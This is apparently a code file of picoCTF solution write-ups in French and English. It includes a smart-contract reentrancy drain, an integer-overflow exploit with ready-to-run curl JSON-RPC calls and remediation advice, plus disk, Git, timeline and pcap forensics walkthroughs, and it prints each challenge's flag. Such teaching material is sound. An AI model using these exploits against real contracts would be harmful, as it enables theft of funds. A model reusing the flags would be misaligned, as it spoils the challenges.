\`\`\`text
Using signer: 0x09db0a93b389bef724429898f539aeb7ac2dd55f

[*] Target bank: 0x6d8da4b12d658a36909ec1c75f81e54b8db4ebf9
    balance before: 10.0 ETH
    attacker deployed: 0x8439d9D900a59af7317dE0881A286385BB32F99C
    attack tx status: 1
    balance after: 0.0 ETH
    revealed: true

[+] FLAG (0x6d8da4b12d658a36909ec1c75f81e54b8db4ebf9): picoCTF{UpDaTe_St4ate5_1st_3d442952}
\`\`\`

---

## 7. Pourquoi le patch attendu est simple

La correction standard suit le pattern **Checks-Effects-Interactions** :

- Vérifier (\`require\`) ✅
- Mettre à jour l’état interne (\`balances[msg.sender] -= amount\`) ✅
- Interagir avec l’extérieur (\`call\`) ensuite ✅

Une alternative robuste : ajouter un \`ReentrancyGuard\`.

---

## 8. Correctif recommandé

Exemple sécurisé :

\`\`\`solidity
function withdraw(uint amount) public {
    require(balances[msg.sender] >= amount, "Insufficient funds available");

    balances[msg.sender] -= amount;

    (bool sent, ) = msg.sender.call{value: amount}("");
    require(sent, "Transfer failed");

    if (!revealed && address(this).balance == 0) {
        revealed = true;
        emit FlagRevealed(flag);
    }
}
\`\`\`

---

## 9. Conclusion

La vulnérabilité est une reentrancy classique causée par un mauvais ordre des opérations dans \`withdraw\`.
Le contrat a été drainé à \`0 ETH\`, \`revealed\` est passé à \`true\`, puis le flag a été récupéré avec \`getFlag()\`.
`
writeupContents["SmartOverflow"] = `# Smart_Overflow (picoCTF) - Writeup detaille

## 1. Enonce et objectif

Challenge: **Smart_Overflow**  
Categorie: Blockchain / Smart Contract  
But: Faire en sorte que le contrat revele le flag, puis lire ce flag via \`getFlag()\`.

Le contrat utilise Solidity \`0.6.12\`, donc les operations arithmetiques sur \`uint256\` **ne revert pas automatiquement** en cas d'overflow/underflow.

---

## 2. Analyse du contrat

Fichier: \`IntOverflowBank.sol\`

Fonctions importantes:

- \`deposit(uint256 amount)\`
- \`getFlag()\`

Code critique:

\`\`\`solidity
function deposit(uint256 amount) external {
    uint256 oldBalance = balances[msg.sender];
    balances[msg.sender] = balances[msg.sender] + amount;

    emit Deposit(msg.sender, amount);
    if (!revealed && balances[msg.sender] < amount) {
        revealed = true;
        emit FlagRevealed(flag);
    }
}
\`\`\`

Le point cle:

- \`balances[msg.sender] = balances[msg.sender] + amount;\` peut **overflow**.
- Le contrat revele le flag si \`balances[msg.sender] < amount\`.

Si on force un overflow, la nouvelle balance devient petite (voire 0), donc cette condition devient vraie.

---

## 3. Pourquoi la condition est exploitable

Sur \`uint256\`, les valeurs sont modulo \`2^256\`.

Si:

- \`old = 1\`
- \`amount = 2^256 - 1\`

Alors:

\`old + amount = 1 + (2^256 - 1) = 2^256 = 0 (mod 2^256)\`

Donc apres \`deposit(amount)\`:

- \`balances[msg.sender] = 0\`
- test: \`0 < 2^256 - 1\` => **true**

Le contrat execute:

- \`revealed = true\`

Ensuite \`getFlag()\` devient accessible.

---

## 4. Strategie d'exploitation

1. Faire un premier \`deposit(1)\` pour avoir une balance non nulle.
2. Faire un second \`deposit(2^256 - 1)\` pour provoquer l'overflow.
3. Appeler \`getFlag()\` pour lire la string du flag.

---

## 5. Interaction RPC (instance de ce solve)

RPC de l'instance:

\`http://mysterious-sea.picoctf.net:58274\`

Adresse du contrat trouvee sur la chaine:

\`0x6d8da4b12d658a36909ec1c75f81e54b8db4ebf9\`

Compte EOA utilise:

\`0x02484cb50aac86eae85610d6f4bf026f30f6627d\`

### 5.1 Selecteurs utilises

- \`deposit(uint256)\` -> \`0xb6b55f25\`
- \`getFlag()\` -> \`0xf9633930\`

### 5.2 Donnees calldata

- \`deposit(1)\`:

\`0xb6b55f250000000000000000000000000000000000000000000000000000000000000001\`

- \`deposit(2^256 - 1)\`:

\`0xb6b55f25ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff\`

### 5.3 Commandes curl (copier/coller)

\`\`\`bash
RPC=http://mysterious-sea.picoctf.net:58274
FROM=0x02484cb50aac86eae85610d6f4bf026f30f6627d
TO=0x6d8da4b12d658a36909ec1c75f81e54b8db4ebf9

# 1) deposit(1)
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_sendTransaction","params":[{"from":"'"$FROM"'","to":"'"$TO"'","data":"0xb6b55f250000000000000000000000000000000000000000000000000000000000000001"}],"id":11}' \\
  "$RPC"

# 2) deposit(2^256 - 1)
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_sendTransaction","params":[{"from":"'"$FROM"'","to":"'"$TO"'","data":"0xb6b55f25ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff"}],"id":12}' \\
  "$RPC"

# 3) getFlag()
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"'"$TO"'","data":"0xf9633930"},"latest"],"id":13}' \\
  "$RPC"
\`\`\`

Le dernier \`eth_call\` renvoie une string ABI-encodee contenant le flag.

---

## 6. Flag obtenu sur cette instance

\`picoCTF{Sm4r7_OverFL0ws_ExI5t_28e96952}\`

---

## 7. Version generique (pour toute nouvelle instance)

Si l'instance change:

1. Recuperer l'adresse du contrat (souvent dans les details challenge ou en lisant le tx de deploiement).
2. Utiliser un compte dispo via \`eth_accounts\`.
3. Rejouer exactement la meme sequence:
   - \`deposit(1)\`
   - \`deposit(2^256 - 1)\`
   - \`getFlag()\`

L'idee reste identique tant que le contrat garde:

- un \`uint256\` sans SafeMath (Solidity < 0.8)
- la condition de type \`newBalance < amount\` apres addition.

---

## 8. Remediation (defense)

Pour corriger:

1. Passer en Solidity \`^0.8.x\` (overflow checks natifs).
2. Ou utiliser une librairie de safe arithmetic (SafeMath) en \`0.6.x\`.
3. Supprimer les conditions de reveal basees sur un comportement d'overflow.

`
writeupContents["BinaryDigit"] = `# Binary Digits (100 pts) - picoCTF

## Énoncé
Le challenge fournit un fichier contenant une longue suite de \`0\` et \`1\` et demande de récupérer une information utile (le flag).

## Fichiers
- \`digits.bin\` : fichier initial du challenge

## Idée de résolution
La première hypothèse naturelle est que cette suite de bits représente des octets (8 bits = 1 byte), donc possiblement un fichier encodé en binaire ASCII (\`0\`/\`1\`).

## 1) Reconnaissance du format
On inspecte le fichier :

\`\`\`bash
file digits.bin
wc -c digits.bin
head -c 200 digits.bin
\`\`\`

Constat :
- c'est du texte ASCII avec de très longues lignes,
- le contenu est presque exclusivement composé de \`0\` et \`1\`.

En regroupant les bits par paquets de 8, le début donne :
- \`11111111 11011000\` = \`FF D8\`

\`FF D8\` correspond à la signature d'un fichier **JPEG**.

## 2) Conversion du bitstream en binaire réel
On convertit chaque groupe de 8 bits en un octet :

\`\`\`bash
perl -0777 -ne '$s=$_; $s=~s/[^01]//g; for($i=0;$i+7<length($s);$i+=8){print chr(oct("0b".substr($s,$i,8)))}' digits.bin > decoded.bin
\`\`\`

Vérification :

\`\`\`bash
file decoded.bin
xxd -l 16 decoded.bin
\`\`\`

Résultat :
- \`decoded.bin\` est bien une image JPEG (JFIF).

## 3) Lecture du contenu de l'image
En ouvrant l'image, on voit du texte rouge au centre contenant le flag.

(Optionnel OCR utilisé pour confirmer rapidement)

\`\`\`bash
tesseract decoded.bin stdout
\`\`\`

## Flag

\`\`\`text
picoCTF{h1dd3n_1n_th3_b1n4ry_3d2e65ba}
\`\`\`

## Pourquoi ça marche
Le challenge encode un fichier binaire (ici une image JPEG) sous forme textuelle de bits. Une fois la reconstruction octet par octet effectuée, on récupère le média original, qui contient directement le flag.

## Script minimal alternatif (Python)

\`\`\`python
bits = ''.join(c for c in open('digits.bin','r',encoding='utf-8',errors='ignore').read() if c in '01')
with open('decoded.bin','wb') as f:
    for i in range(0, len(bits)-7, 8):
        f.write(int(bits[i:i+8], 2).to_bytes(1, 'big'))
\`\`\`
`
writeupContents["Disko4"] = `# picoCTF Forensics - DISKO 4 (200 pts)

## Informations du challenge
- **Nom**: DISKO 4  
- **Catégorie**: Forensics  
- **Auteur**: Darkraicg492  
- **Description**: *Can you find the flag in this disk image? This time I deleted the file!*  
- **Indice**: *How would you look for deleted files?*  

## Objectif
Analyser une image disque compressée, retrouver un fichier supprimé, puis extraire le flag au format \`picoCTF{...}\`.

## Fichiers fournis
- \`disko-4.dd.gz\` (image disque compressée)

## Environnement et outils
- Shell: \`zsh\`
- Outils utilisés:
  - \`gzip\`
  - \`file\`
  - Sleuth Kit:
    - \`fsstat\`
    - \`fls\`
    - \`icat\`

## Étapes détaillées

### 1. Vérifier le contenu du dossier
\`\`\`bash
ls -la
\`\`\`

On trouve principalement:
- \`disko-4.dd.gz\`

### 2. Décompresser l'image
\`\`\`bash
gzip -dk disko-4.dd.gz
ls -lh
\`\`\`

Résultat:
- \`disko-4.dd\` (image brute de 100 MB)

### 3. Identifier le système de fichiers
\`\`\`bash
fsstat disko-4.dd
\`\`\`

Observation clé:
- **File System Type: FAT32**
- Le système de fichiers commence directement au secteur 0 (pas besoin d'offset de partition ici).

### 4. Lister les fichiers (y compris supprimés)
Pour voir récursivement les entrées:
\`\`\`bash
fls -r disko-4.dd
\`\`\`

Pour cibler uniquement les entrées supprimées:
\`\`\`bash
fls -rd disko-4.dd
\`\`\`

Entrées supprimées observées:
\`\`\`text
r/r * 522629: log/messages
r/r * 532021: log/dont-delete.gz
\`\`\`

Le fichier \`log/dont-delete.gz\` est suspect et probablement lié au challenge.

### 5. Extraire le fichier supprimé
On récupère le contenu via l'inode \`532021\`:
\`\`\`bash
icat disko-4.dd 532021 > /tmp/dont-delete.gz
file /tmp/dont-delete.gz
\`\`\`

Vérification:
- Fichier gzip valide (\`gzip compressed data\`)

### 6. Décompresser et lire le contenu
\`\`\`bash
gzip -dc /tmp/dont-delete.gz
\`\`\`

Sortie obtenue:
\`\`\`text
Here is your flag
picoCTF{d3l_d0n7_h1d3_w3ll_bc352004}
\`\`\`

## Flag
\`picoCTF{d3l_d0n7_h1d3_w3ll_bc352004}\`

## Pourquoi cette approche fonctionne
- Sur FAT32, la suppression classique retire l'entrée logique du répertoire mais les données peuvent rester présentes.
- \`fls -d\` permet d'énumérer les entrées supprimées.
- \`icat\` permet d'extraire directement le contenu associé à l'inode/entrée référencée.
- La présence d'un \`.gz\` supprimé dans \`log/\` était un excellent indicateur pour retrouver rapidement le flag.

## Méthode générique réutilisable (forensics disque)
1. Identifier le FS (\`fsstat\`, \`mmls\` si partitionné).
2. Lister les entrées supprimées (\`fls -rd\` avec offset si nécessaire).
3. Extraire les candidats (\`icat\`).
4. Tester les formats (\`file\`, \`strings\`, décompression).
5. Rechercher le pattern du flag (\`picoCTF{\`).

`
writeupContents["ForensicGit"] = `# Forensics Git 0 - Writeup

## Challenge
- Name: Forensics Git 0
- Category: Forensics
- Points: 200

## Goal
Recover the \`picoCTF{...}\` flag from the provided disk image.

## Files
- \`disk.img.gz\`

## Steps

1. Decompress and identify the image type:

\`\`\`bash
gzip -dk disk.img.gz
file disk.img
\`\`\`

\`disk.img\` is a raw MBR disk image with multiple partitions.

2. List partitions with Sleuth Kit:

\`\`\`bash
mmls disk.img
\`\`\`

Important Linux partition offsets:
- Partition 1: \`2048\`
- Partition 3: \`1140736\`

3. Enumerate files on the root partition and look for Git artifacts:

\`\`\`bash
fls -o 1140736 -r disk.img > /tmp/fls_root.txt
rg -ni "\\.git|flag|pico" /tmp/fls_root.txt
\`\`\`

A \`.git\` directory appears in the filesystem.

4. Inspect that \`.git\` directory (inode \`65665\` in this image):

\`\`\`bash
fls -o 1140736 -r disk.img 65665
\`\`\`

This reveals a minimal Git repo with:
- \`refs/heads/master\`
- three loose objects under \`.git/objects/...\`

5. Extract required Git files using \`icat\`:

\`\`\`bash
mkdir -p /tmp/fgit/.git/objects/{46,18,32} /tmp/fgit/.git/refs/heads

icat -o 1140736 disk.img 65688 > /tmp/fgit/.git/HEAD
icat -o 1140736 disk.img 65702 > /tmp/fgit/.git/refs/heads/master
icat -o 1140736 disk.img 65695 > /tmp/fgit/.git/objects/46/064ac3ab7afd9a95bc1224aa8b4cef23741fcc
icat -o 1140736 disk.img 65698 > /tmp/fgit/.git/objects/18/6ca660f488a4e4cdd92e7678fcfa3da478aee7
icat -o 1140736 disk.img 65700 > /tmp/fgit/.git/objects/32/7681bb38cf467cec328eec9707b240e3e74ced
\`\`\`

6. Read the commit/tree/blob objects:

\`\`\`bash
GIT_DIR=/tmp/fgit/.git git log --oneline --decorate --all
GIT_DIR=/tmp/fgit/.git git cat-file -p 327681bb38cf467cec328eec9707b240e3e74ced
\`\`\`

The commit message states:

\`Wrap this phrase in the flag format: g17_1n_7h3_d15k_041217d8\`

7. Apply picoCTF format:

\`picoCTF{g17_1n_7h3_d15k_041217d8}\`

## Final Flag

\`picoCTF{g17_1n_7h3_d15k_041217d8}\`
`
writeupContents["ForensicGit1"] = `# Forensics Git 1 — Writeup détaillé

## Informations du challenge
- Nom: **Forensics Git 1**
- Catégorie: Forensics
- Points: 300
- Auteur: LT 'syreal' Jones
- Objectif: retrouver un flag caché dans une image disque.
- Indice clé: *How can you checkout the files of a previous commit?*

---

## Objectif technique
L’énoncé et l’indice suggèrent fortement:
1. qu’un dépôt Git est présent dans l’image disque,
2. que le flag existait dans un ancien commit,
3. puis a été supprimé dans un commit plus récent.

Il faut donc:
- analyser l’image disque,
- retrouver le dépôt Git,
- examiner l’historique,
- récupérer le contenu du fichier dans un commit précédent.

---

## 1) Inspection initiale de l’image

### Fichiers disponibles
\`\`\`bash
ls -la
\`\`\`
On trouve:
- \`disk (1).img.gz\`

### Décompression
\`\`\`bash
gzip -dk "disk (1).img.gz"
\`\`\`
On obtient:
- \`disk (1).img\` (~1 Go)

### Type de l’image
\`\`\`bash
file "disk (1).img"
\`\`\`
Résultat utile:
- image **DOS/MBR**
- plusieurs partitions Linux (dont ext)

---

## 2) Cartographie des partitions

\`\`\`bash
mmls "disk (1).img"
\`\`\`
Sortie pertinente:
- Partition Linux #1: start sector \`2048\`
- Swap: start sector \`616448\`
- Partition Linux #2: start sector \`1140736\`

La partition Linux #2 ressemble à la racine d’un système (\`/home\`, \`/etc\`, \`/usr\`, etc.).

---

## 3) Exploration de la partition contenant \`/home\`

### Vérifier la racine
\`\`\`bash
fls -o 1140736 "disk (1).img" | head -n 80
\`\`\`
On voit \`home\`, \`etc\`, \`usr\`, etc.

### Explorer \`/home\`
\`\`\`bash
fls -o 1140736 -r "disk (1).img" 64770 | head -n 200
\`\`\`
Chemin intéressant trouvé:
- \`/home/ctf-player/Code/secrets/.git\`

On repère un dépôt Git et ses objets:
- \`.git/refs/heads/master\`
- \`.git/objects/...\`
- \`.git/logs/...\`

---

## 4) Reconstruction locale du dépôt Git

L’approche fiable consiste à extraire les fichiers \`.git\` nécessaires via \`icat\` (à partir des inodes trouvés avec \`fls\`), puis à laisser Git parser l’historique.

Exemple des commandes utilisées:

\`\`\`bash
mkdir -p /tmp/fg1_git/.git/{objects/{f1,a6,17,4b,5f},refs/heads,logs/refs/heads}

icat -o 1140736 "disk (1).img" 65688 > /tmp/fg1_git/.git/HEAD
icat -o 1140736 "disk (1).img" 65711 > /tmp/fg1_git/.git/refs/heads/master
icat -o 1140736 "disk (1).img" 65685 > /tmp/fg1_git/.git/config
icat -o 1140736 "disk (1).img" 65704 > /tmp/fg1_git/.git/logs/HEAD
icat -o 1140736 "disk (1).img" 65707 > /tmp/fg1_git/.git/logs/refs/heads/master

icat -o 1140736 "disk (1).img" 65695 > /tmp/fg1_git/.git/objects/f1/50f47a5dabfb4397706aa18905df936595a86e
icat -o 1140736 "disk (1).img" 65698 > /tmp/fg1_git/.git/objects/a6/2340e078686778969b9a555fc722147cf14e5a
icat -o 1140736 "disk (1).img" 65700 > /tmp/fg1_git/.git/objects/17/7789af0b300e043ea8f54ea57d6cee352291ae
icat -o 1140736 "disk (1).img" 65708 > /tmp/fg1_git/.git/objects/4b/825dc642cb6eb9a060e54bf8d69288fbee4904
icat -o 1140736 "disk (1).img" 65709 > /tmp/fg1_git/.git/objects/5f/b8194539c770a830b8ba089a50778c07072b03
\`\`\`

Validation:
\`\`\`bash
cd /tmp/fg1_git
git rev-parse --is-inside-work-tree
\`\`\`
Renvoie \`true\`.

---

## 5) Analyse de l’historique Git

\`\`\`bash
git log --oneline --decorate --all
\`\`\`
Historique:
- \`5fb8194 (HEAD -> master) Remove flag\`
- \`177789a Add flag\`

Le commit courant supprime le flag; il faut lire le commit précédent.

### Vérifier les fichiers affectés
\`\`\`bash
git show --name-only --pretty=fuller 177789a
git show --name-only --pretty=fuller 5fb8194
\`\`\`
Dans les deux cas, fichier concerné: \`flag.txt\`.

### Lire le flag depuis l’ancien commit
\`\`\`bash
git show 177789a:flag.txt
\`\`\`

Résultat:

\`\`\`text
picoCTF{g17_r3m3mb3r5_d4ddf904}
\`\`\`

---

## Flag final

\`\`\`text
picoCTF{g17_r3m3mb3r5_d4ddf904}
\`\`\`

---

## Pourquoi l’indice était important
L’indice (*checkout previous commit*) pointe exactement la logique Git suivante:
- un secret a existé,
- il a été supprimé ensuite,
- mais l’objet Git persiste dans l’historique.

En pratique, sur un dépôt classique accessible directement:
\`\`\`bash
git checkout <ancien_commit>
cat flag.txt
\`\`\`
Ou sans checkout:
\`\`\`bash
git show <ancien_commit>:flag.txt
\`\`\`

Ici, le dépôt était dans une image disque forensique, donc il fallait d’abord le reconstruire/extraire.
`
writeupContents["ForensicGit2"] = `# Forensics Git 2 - Writeup Detaille

## Informations du challenge
- **Nom**: Forensics Git 2
- **Categorie**: Forensics
- **Points**: 400
- **Auteur**: LT 'syreal' Jones
- **Hint important**: la suppression a ete interrompue avant la destruction des objets Git.

## Objectif
Recuperer un depot Git supprime partiellement depuis une image disque compressee, puis retrouver le flag \`picoCTF{...}\`.

## Fichiers de depart
On commence avec:
- \`disk.img.gz\`

## Strategie globale
1. Decompresser l'image disque.
2. Identifier les partitions et la partition racine Linux.
3. Explorer le systeme de fichiers avec Sleuth Kit (\`fls\`, \`icat\`) sans montage.
4. Retrouver le dossier du projet Git supprime.
5. Extraire les metadonnees \`.git\` et les objets.
6. Rejouer l'historique des commits pour recuperer le fichier supprime contenant le flag.

---

## 1) Inspection initiale
\`\`\`bash
file disk.img.gz
gzip -dk disk.img.gz
file disk.img
\`\`\`

Resultat utile:
- \`disk.img\` est une image MBR avec plusieurs partitions Linux.

## 2) Identifier les partitions
\`\`\`bash
mmls disk.img
\`\`\`

Sortie cle:
- Partition Linux #1 commence a \`2048\`
- Partition swap
- Partition Linux #3 commence a \`1140736\`

La partition montee sur \`/\` est la #3 (offset \`1140736\`), verifie avec:
\`\`\`bash
fsstat -o 1140736 disk.img | head
\`\`\`

## 3) Recherche du depot cible
Lister recursivement et chercher les indices Git:
\`\`\`bash
fls -o 1140736 -r disk.img | rg "\\.git|home|ctf|Code"
\`\`\`

Chemin interessant retrouve:
- \`/home/ctf-player/Code/killer-chat-app/.git\`

Verification de l'arborescence:
\`\`\`bash
fls -o 1140736 disk.img 64770      # /home
fls -o 1140736 disk.img 64771      # /home/ctf-player
fls -o 1140736 disk.img 65663      # /home/ctf-player/Code
fls -o 1140736 disk.img 65664      # /home/ctf-player/Code/killer-chat-app
\`\`\`

On voit notamment:
- \`.git/objects/...\` (objets Git presents)
- \`logs/1.txt\`, \`logs/2.txt\`, \`logs/4.txt\`
- absence de \`logs/3.txt\` dans l'etat final

## 4) Exploiter les logs Git recuperes
Le fichier \`.git/logs/HEAD\` contient l'historique des commits, meme si certaines refs ont disparu:
\`\`\`bash
icat -o 1140736 disk.img 65707
\`\`\`

On y voit la sequence:
- \`Add netcat scripts\`
- \`Add video game chat log\`
- \`Add TV show chat log\`
- \`Add secret hideout chat log\`
- \`Remove secret hideout log\`
- \`Add random chat log\`

Ce pattern montre clairement qu'un fichier sensible a ete ajoute puis supprime.

## 5) Reconstruction locale minimale du depot
Comme les objets Git sont intacts, on extrait les fichiers de \`killer-chat-app\` vers un dossier local temporaire (ex: \`/tmp/for2/repo\`) en utilisant \`fls\` + \`icat\`, puis on recree les dossiers refs manquants:
\`\`\`bash
mkdir -p /tmp/for2/repo/.git/refs/heads /tmp/for2/repo/.git/refs/tags /tmp/for2/repo/.git/branches
\`\`\`

Ensuite, on peut utiliser les commandes Git en mode plomberie:
\`\`\`bash
git --git-dir=.git cat-file -t <commit>
git --git-dir=.git cat-file -p <commit>
git --git-dir=.git ls-tree -r --name-only <commit>
\`\`\`

## 6) Identifier le commit contenant le fichier supprime
Commit cle:
- \`e80b38b3322a5ba32ac07076ef5eeb4a59449875\` -> message: **Add secret hideout chat log**

Arbre de ce commit:
\`\`\`bash
git --git-dir=.git ls-tree -r --name-only e80b38b3322a5ba32ac07076ef5eeb4a59449875
\`\`\`

Contient:
- \`logs/3.txt\`

Extraction du contenu:
\`\`\`bash
git --git-dir=.git show e80b38b3322a5ba32ac07076ef5eeb4a59449875:logs/3.txt
\`\`\`

Contenu obtenu:
\`\`\`text
Rex: Meet at the old arcade basement for the secret hideout.
Jay: Ask Rusty at the door and use password picoCTF{g17_r35cu3_16ac6bf3}.
Rex: Bring the decoder map so we can plan the route.
\`\`\`

## Flag
\`picoCTF{g17_r35cu3_16ac6bf3}\`

---

## Pourquoi cette methode marche
- Une suppression de fichier Git classique ne detruit pas l'historique deja commit.
- Tant que les objets (\`.git/objects\`) ne sont pas ecrases, on peut recuperer:
  - commits
  - trees
  - blobs
- Ici, l'attaque de suppression etait interrompue avant destruction des objets, exactement comme annonce dans le hint.

## Points forensics importants a retenir
- Toujours verifier les offsets de partition avant extraction.
- \`fls\` + \`icat\` permettent d'analyser une image sans montage.
- Les fichiers de log Git (\`.git/logs/HEAD\`) peuvent sauver l'historique meme sans refs.
- Un fichier supprime du working tree peut rester lisible via un commit precedent.
`
writeupContents["Timeline"] = `# picoCTF - Timeline 0 (100 pts)

## Énoncé
On nous fournit une image disque compressée \`partition4.img.gz\` et les indices suivants :

- Créer une timeline MAC avec Sleuth Kit.
- Un mauvais timestomping peut laisser des timestamps très anciens.
- Le résultat final doit être au format \`picoCTF{...}\`.

## Objectif
Trouver le flag caché dans l'image disque via une analyse forensique temporelle.

## Environnement / outils
- \`fls\`
- \`mactime\`
- \`fsstat\`
- \`istat\`
- \`icat\`
- \`base64\`

## 1) Préparation de l'image

\`\`\`bash
gzip -dk partition4.img.gz
ls -lh
\`\`\`

Résultat : image extraite \`partition4.img\` (~467 MB).

## 2) Vérifier le système de fichiers

\`\`\`bash
fsstat partition4.img | sed -n '1,120p'
\`\`\`

Observation : système de fichiers \`Ext4\`.

## 3) Générer un bodyfile puis une timeline MAC

\`\`\`bash
fls -r -m / partition4.img > bodyfile.txt
mactime -b bodyfile.txt -d > timeline.csv
head -n 5 timeline.csv
\`\`\`

On inspecte les premières entrées triées chronologiquement. Une entrée saute immédiatement aux yeux :

- Date : \`Tue Jan 01 1985 18:00:00\`
- Fichier : \`/bin/bcab\`
- Inode : \`4945\`

Cette date est anormalement ancienne par rapport au reste de l'image, ce qui correspond exactement à l'indice sur le timestomping.

## 4) Pivot sur l'inode suspect

\`\`\`bash
istat partition4.img 4945
\`\`\`

Points importants :
- fichier alloué
- taille : 41 octets
- les 4 timestamps (A/M/C/Birth) sont alignés sur 1985

## 5) Extraire le contenu du fichier

\`\`\`bash
icat partition4.img 4945 | xxd
\`\`\`

Contenu brut observé :

\`NzFtMzExbjNfMHU3MTEzcl9oM3JfNDNhMmU3YWYK\`

Ce bloc ressemble à du Base64.

## 6) Décodage

\`\`\`bash
icat partition4.img 4945 | tr -d '\\n' | base64 -d
\`\`\`

Sortie décodée :

\`71m311n3_0u7113r_h3r_43a2e7af\`

## 7) Construction du flag picoCTF

Format demandé : \`picoCTF{...}\`

Flag final :

\`picoCTF{71m311n3_0u7113r_h3r_43a2e7af}\`

## Pourquoi cette approche fonctionne
- La timeline MAC révèle les incohérences temporelles plus vite qu'une exploration manuelle exhaustive.
- Le timestomping mal fait laisse un artefact très visible (1985).
- L'artefact mène directement à un petit fichier encodé contenant le token du flag.
`
writeupContents["Timeline1"] = `# picoCTF - Timeline 1 (Forensics)

## Informations du challenge

- **Nom**: Timeline 1
- **Catégorie**: Forensics
- **Points**: 300
- **Auteur**: LT 'syreal' Jones
- **Objectif**: retrouver le flag dans une image disque, en s'aidant d'une timeline MACB (Sleuthkit).

## Indices fournis

Les indices donnent une stratégie claire:

1. Créer une timeline MAC avec Sleuthkit.
2. Regarder les timestamps récents.
3. Porter attention à des timestamps proches d'une action anti-forensic.
4. Filtrer les nouveaux fichiers avec \`macb\`.

## Fichier fourni

- \`partition4.img.gz\`

## Démarche complète

### 1) Décompression de l'image

\`\`\`bash
gzip -dk partition4.img.gz
\`\`\`

On obtient:

- \`partition4.img\` (image disque analysable)

### 2) Vérification du type de système de fichiers

\`\`\`bash
fsstat partition4.img
\`\`\`

Résultat utile:

- File System Type: \`Ext4\`
- Last Written at: \`2025-12-01 22:42:39 (WAT)\`
- Last Mounted at: \`2025-12-01 22:41:31 (WAT)\`

Ces infos confirment une activité récente en décembre 2025.

### 3) Génération de la timeline MACB

Création du bodyfile:

\`\`\`bash
fls -r -m / partition4.img > bodyfile.txt
\`\`\`

Conversion bodyfile -> timeline:

\`\`\`bash
mactime -b bodyfile.txt > timeline.csv
\`\`\`

### 4) Tri sur les événements récents et recherche \`macb\`

Inspection des derniers événements:

\`\`\`bash
tail -n 120 timeline.csv
\`\`\`

Filtrage des entrées marquées \`macb\`:

\`\`\`bash
rg "macb" timeline.csv
\`\`\`

Point clé observé dans la timeline (zone la plus récente):

- \`Mon Dec 01 2025 22:50:07\` -> \`/etc/chat\` avec marqueur \`macb\`
- Très proche d'événements système liés à l'arrêt de la machine (\`shutdown\`, \`poweroff\`)
- Présence de \`/usr/bin/shred\` proche temporellement, ce qui correspond à l'indice anti-forensic

Conclusion intermédiaire:

- Le fichier \`/etc/chat\` est hautement suspect (fichier récent, timestamp critique, contexte anti-forensic).

### 5) Extraction du contenu du fichier suspect

Dans la timeline, \`/etc/chat\` correspond à l'inode \`32716\`.

Extraction:

\`\`\`bash
icat partition4.img 32716
\`\`\`

Contenu récupéré:

\`\`\`text
NTczNDE3aDEzcl83aDRuXzdoM18xNDU3XzU4NTI3YmIyMjIK
\`\`\`

Cette chaîne ressemble à du Base64.

Décodage:

\`\`\`bash
echo 'NTczNDE3aDEzcl83aDRuXzdoM18xNDU3XzU4NTI3YmIyMjIK' | base64 -d
\`\`\`

Résultat:

\`\`\`text
573417h13r_7h4n_7h3_1457_58527bb222
\`\`\`

## Flag final

Format picoCTF:

\`\`\`text
picoCTF{573417h13r_7h4n_7h3_1457_58527bb222}
\`\`\`

## Résumé rapide

La résolution repose sur la méthode forensics classique:

1. Construire une timeline MACB.
2. Se concentrer sur les timestamps les plus récents.
3. Corréler avec une action anti-forensic.
4. Extraire le fichier créé/modifié au bon moment.
5. Décoder son contenu pour obtenir le flag.
`
writeupContents["Rogue Tower"] = `# Rogue Tower (picoCTF) - Writeup
Author: K1llTh3m

## Challenge Summary
A suspicious cell tower is broadcasting in the network. We must:
1. Identify the rogue tower.
2. Find the compromised device that connected to it.
3. Recover the exfiltrated flag.

Hints:
- Unauthorized test network broadcasts on UDP port 55000.
- Check HTTP User-Agent headers for the device.
- Encryption key is derived from the victim device IMSI.
- Exfiltrated data is split across multiple HTTP POST requests.

---

## 1) Identify the Rogue Tower (UDP 55000)
Look for UDP broadcasts on port 55000.

Command:
\`\`\`bash
tshark -r rogue_tower.pcap -Y "udp.port==55000" -T fields -e frame.number -e ip.src -e ip.dst -e udp.srcport -e udp.dstport -e data
\`\`\`

Relevant output (hex payloads decoded):
\`\`\`
CARRIER: Verizon PLMN=310410 CELLID=25290
CARRIER: AT&T PLMN=310410 CELLID=25291
UNAUTHORIZED-TEST-NETWORK PLMN=00101 CELLID=97605
\`\`\`

The rogue tower is the one announcing:
\`\`\`
UNAUTHORIZED-TEST-NETWORK PLMN=00101 CELLID=97605
\`\`\`

So the rogue tower’s cell ID is **97605**.

---

## 2) Find the Compromised Device (HTTP User-Agent)
Filter HTTP traffic and inspect \`User-Agent\` headers. The hint says the device connected to the rogue tower, so look for a \`CELL\` matching **97605**.

Command:
\`\`\`bash
tshark -r rogue_tower.pcap -Y "http.user_agent" -T fields -e ip.src -e ip.dst -e http.user_agent | sort | uniq -c
\`\`\`

Output of interest:
\`\`\`
10.100.97.10 -> 198.51.100.8  MobileDevice/1.0 (IMSI:310410073710709; CELL:97605)
\`\`\`

Thus, the compromised device is:
\`\`\`
IP: 10.100.97.10
IMSI: 310410073710709
\`\`\`

---

## 3) Extract Exfiltrated Data (HTTP POSTs)
The exfil data is split across multiple HTTP POST requests from the compromised device.

Command:
\`\`\`bash
tshark -r rogue_tower.pcap -Y "http.request.method==POST && ip.src==10.100.97.10" \\
  -T fields -e frame.number -e http.host -e http.request.uri -e http.content_type -e http.file_data
\`\`\`

Captured chunks (hex):
\`\`\`
52317055586e4e6a64
6b4a46413142454132
6854436c7466614555
4151414e4c61464a57
557764535667465454
673d3d
\`\`\`

Concatenate and hex-decode to recover the base64 blob:
\`\`\`
R1pUXnNjdkJFA1BEA2hTCltfaEUAQANLaFJWUwdSVgFTTg==
\`\`\`

---

## 4) Derive the Key from IMSI
Hint: encryption key is derived from IMSI.

IMSI:
\`\`\`
310410073710709
\`\`\`

Using a known-plaintext trick with \`picoCTF{\` (typical flag prefix), XORing reveals the key bytes:
\`\`\`
73710709
\`\`\`

This is the last 8 digits of the IMSI — matching the hint’s "derived from IMSI".

So the XOR key is:
\`\`\`
73710709
\`\`\`

---

## 5) Decrypt to Recover Flag
Process:
1. Base64-decode the blob.
2. XOR with repeating key \`73710709\`.

Python snippet:
\`\`\`python
import base64

